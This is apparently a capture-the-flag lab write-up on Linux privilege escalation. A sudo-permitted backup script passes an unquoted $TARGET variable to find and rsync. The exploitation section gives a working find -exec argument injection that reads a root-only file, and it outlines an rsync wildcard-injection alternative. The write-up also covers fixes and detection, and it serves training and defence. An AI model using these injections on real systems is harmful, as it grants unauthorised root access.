# Linux Intermediate — Level 28: Restricted Sudo Execution

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** Medium / 150 pts
- **Date solved:** 2026-12-03
- **Flag:** `CTF{REDACTED}` (read from the screenshot; the `l` in `PigqlBdM` is a lowercase L — copy from the terminal when submitting)

## Objective
Starting as the unprivileged user `student`, who has **passwordless sudo for one custom script**, abuse that script to read `/root/classified_key.txt` (which `student` cannot read directly).

## Key concept: restricted sudo + argument injection
`sudo -l` lists what a user may run as root. A rule like `(ALL) NOPASSWD: /usr/local/bin/backup_mgr.sh` means *only* that script runs as root, no password. Admins assume that's safe, but if the script passes **unquoted, user-controlled input** into another command, the attacker can smuggle in extra arguments. Here the script runs `find $TARGET …` with `$TARGET` unquoted, so a crafted `TARGET` injects `find`'s `-exec` predicate and runs an arbitrary command **as root** (MITRE **T1548.003: Sudo and Sudo Caching**, exploiting a CWE-78 command/argument injection).

## Trail
```
sudo -l
  └─ (ALL) NOPASSWD: /usr/local/bin/backup_mgr.sh   ◀ one custom script, run as root
       │
cat /usr/local/bin/backup_mgr.sh
  └─ --inspect: /usr/bin/find $TARGET -maxdepth 2 -type f   ◀ $TARGET UNQUOTED (arg injection)
  └─ --archive: rsync -av $TARGET "$BACKUP_DIR/"            ◀ also unquoted (rsync -e wildcard injection)
       │
sudo backup_mgr.sh --inspect '/root -exec cat /root/classified_key.txt ;'
  └─ becomes: find /root -exec cat /root/classified_key.txt ; -maxdepth 2 -type f
       └─ find runs cat AS ROOT on the matched file ──▶ CTF{REDACTED} 🎯
          (printed once per match; a harmless -maxdepth "global option" warning appears first)
```

## Enumeration

| Command | Finding |
|---|---|
| `cat README.txt` | Goal: use delegated sudo rights to read `/root/classified_key.txt` |
| `sudo -l` | `(ALL) NOPASSWD: /usr/local/bin/backup_mgr.sh` — one script, run as root, no password |
| `ls -la /usr/local/bin/backup_mgr.sh` | Root-owned, not writable by `student` (so no direct edit — must exploit the logic) |
| `cat /usr/local/bin/backup_mgr.sh` | `--inspect` runs `find $TARGET …` and `--archive` runs `rsync -av $TARGET …`, both with **`$TARGET` unquoted** |

## Exploitation
The `--inspect` branch is the cleanest. `$TARGET` is unquoted, so word-splitting lets us append `find` predicates:
```bash
sudo /usr/local/bin/backup_mgr.sh --inspect '/root -exec cat /root/classified_key.txt ;'
```
Inside the script this expands to:
```
find /root -exec cat /root/classified_key.txt ; -maxdepth 2 -type f
```
- Single quotes keep it as one `$2`; the **unquoted `$TARGET`** then splits it into separate `find` arguments.
- `-exec cat /root/classified_key.txt ;` runs `cat` **as root** → prints the flag.
- The trailing `;` ends the `-exec` (protected from the outer shell by the single quotes).

**Alternative (`--archive`, rsync wildcard injection):** plant a file named `-e sh exploit.sh` in a world-writable dir, then `sudo backup_mgr.sh --archive /tmp/*` makes the glob expand into rsync flags that execute `exploit.sh` as root.

### Evidence
![cat backup_mgr.sh — find/rsync with unquoted $TARGET](screenshots/linux-intermediate-level-28-script.png)
![sudo backup_mgr.sh --inspect injection → cat runs as root → flag](screenshots/linux-intermediate-level-28-flag.png)

## How to spot this
- `sudo -l` showing a **custom script** (not a known binary) = read the script; the exploit is in its logic, not GTFOBins.
- Grep the script for **unquoted variables** passed to commands (`find $X`, `rsync $X`, `tar $X`, `eval`, backticks). Unquoted = injection surface.
- Commands with a "run a command" feature (`find -exec`, `rsync -e`, `tar --checkpoint-action`, `awk system()`) are the payload delivery once you can inject arguments.

## Takeaways
- Three privesc paths now: **L26 cron** (writable script run by root), **L27 SUID** (misconfigured setuid binary), **L28 sudo** (delegated command with injectable logic).
- Root cause here is **unquoted user input in a privileged script** (CWE-78 / CWE-88). The fix: quote every variable (`find "$TARGET"`), validate the input is a real path (reject anything with spaces/flags), and never run attacker-influenced data through a command that has an exec feature.
- Security angle (blue team): audit all `sudoers` NOPASSWD entries, especially ones pointing at **custom scripts** — those scripts become part of the trust boundary. Detection: a sudo-invoked script spawning `cat`/`sh` against `/root/*`, or `find … -exec` launched via sudo (T1548.003). Harden with `sudo -l` reviews, `visudo` command restrictions, and avoiding wrapper scripts that take free-form path arguments.
